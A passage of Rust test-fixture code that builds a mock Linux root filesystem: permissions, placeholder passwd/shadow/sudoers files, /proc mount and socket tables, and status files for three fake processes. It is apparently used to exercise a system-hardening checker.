        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(rootfs.join("tmp"), std::fs::Permissions::from_mode(0o1777))
            .unwrap();
        std::fs::set_permissions(rootfs.join("var/tmp"), std::fs::Permissions::from_mode(0o1777))
            .unwrap();
        std::fs::set_permissions(rootfs.join("root"), std::fs::Permissions::from_mode(0o700))
            .unwrap();
        std::fs::set_permissions(
            rootfs.join("etc/orders-api"),
            std::fs::Permissions::from_mode(0o700),
        )
        .unwrap();
        std::fs::set_permissions(
            rootfs.join("etc/shadow"),
            std::fs::Permissions::from_mode(0o640),
        )
        .unwrap();
    }
    std::fs::write(rootfs.join("etc/passwd"), "root:x:0:0:root:/root:/bin/bash\n").unwrap();
    std::fs::write(rootfs.join("etc/shadow"), "root:!:19700:0:99999:7:::\n").unwrap();
    std::fs::write(rootfs.join("etc/sudoers"), "root ALL=(ALL:ALL) ALL\n").unwrap();
    std::fs::write(rootfs.join("proc/modules"), "nft_chain_nat 16384 0 - Live 0x0\n").unwrap();
    std::fs::write(
        rootfs.join("proc/mounts"),
        "tmpfs /tmp tmpfs rw,nosuid,nodev,noexec,relatime 0 0\ntmpfs /var/tmp tmpfs rw,nosuid,nodev,noexec,relatime 0 0\ntmpfs /dev/shm tmpfs rw,nosuid,nodev,noexec,relatime 0 0\nproc /proc proc rw,nosuid,nodev,noexec,relatime,hidepid=invisible,subset=pid 0 0\n",
    )
    .unwrap();
    for entry in std::fs::read_dir(rootfs.join("proc")).unwrap().flatten() {
        if entry
            .file_name()
            .to_string_lossy()
            .chars()
            .all(|c| c.is_ascii_digit())
        {
            let _ = std::fs::remove_dir_all(entry.path());
        }
    }
    let _ = std::fs::remove_file(rootfs.join("proc/net/raw"));
    write_proc(
        rootfs,
        1,
        "systemd",
        "/sbin/init",
        0,
        "/usr/lib/systemd/systemd",
        true,
        2,
        "0000003fffffffff",
        &[],
        &["PATH=/usr/bin"],
    );
    write_proc(
        rootfs,
        410,
        "adamant-capsule",
        "/usr/local/bin/adamant-capsule run",
        61200,
        "/usr/local/bin/adamant-capsule",
        true,
        2,
        "0000000000000000",
        &[20001],
        &["PATH=/usr/bin:/bin"],
    );
    write_proc(
        rootfs,
        411,
        "orders-api",
        "/srv/orders-api/orders-api",
        61200,
        "/srv/orders-api/orders-api",
        true,
        2,
        "0000000000000000",
        &[20002],
        &["PATH=/usr/bin:/bin", "LANG=C.UTF-8"],
    );
    std::fs::write(
        rootfs.join("proc/net/tcp"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 00000000:20FB 00000000:0000 0A 00000000:00000000 00:00000000 00000000 61200        0 20001 1 0000000000000000 100 0 0 10 0\n\
   1: 0100007F:0BB8 00000000:0000 0A 00000000:00000000 00:00000000 00000000 61200        0 20002 1 0000000000000000 100 0 0 10 0\n",
    )
    .unwrap();
    std::fs::write(
        rootfs.join("proc/net/udp"),
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops\n",
    )
    .unwrap();
}

#[allow(clippy::too_many_arguments)]
fn write_proc(
    rootfs: &Path,
    pid: u32,
    comm: &str,
    cmdline: &str,
    uid: u32,
    exe_link: &str,
    no_new_privs: bool,
    seccomp: u8,
    cap_eff: &str,
    socket_inodes: &[u64],
    env_vars: &[&str],
) {
    let p_dir = rootfs.join(format!("proc/{pid}"));
    std::fs::create_dir_all(p_dir.join("fd")).unwrap();
    std::fs::write(p_dir.join("comm"), format!("{comm}\n")).unwrap();
    std::fs::write(p_dir.join("cmdline"), cmdline.replace(' ', "\0")).unwrap();
    std::fs::write(p_dir.join("environ"), env_vars.join("\0")).unwrap();
    std::fs::write(p_dir.join("exe_link"), format!("{exe_link}\n")).unwrap();
    let nnp = if no_new_privs { 1 } else { 0 };
    std::fs::write(
        p_dir.join("status"),
        format!("Name:\t{comm}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\nNoNewPrivs:\t{nnp}\nSeccomp:\t{seccomp}\nCapEff:\t{cap_eff}\nCapPrm:\t{cap_eff}\n"),
    )
    .unwrap();
    for (idx, ino) in socket_inodes.iter().enumerate() {
        std::fs::write(
            p_dir.join("fd").join((idx + 3).to_string()),
            format!("socket:[{ino}]"),
        )
        .unwrap();
    }
}
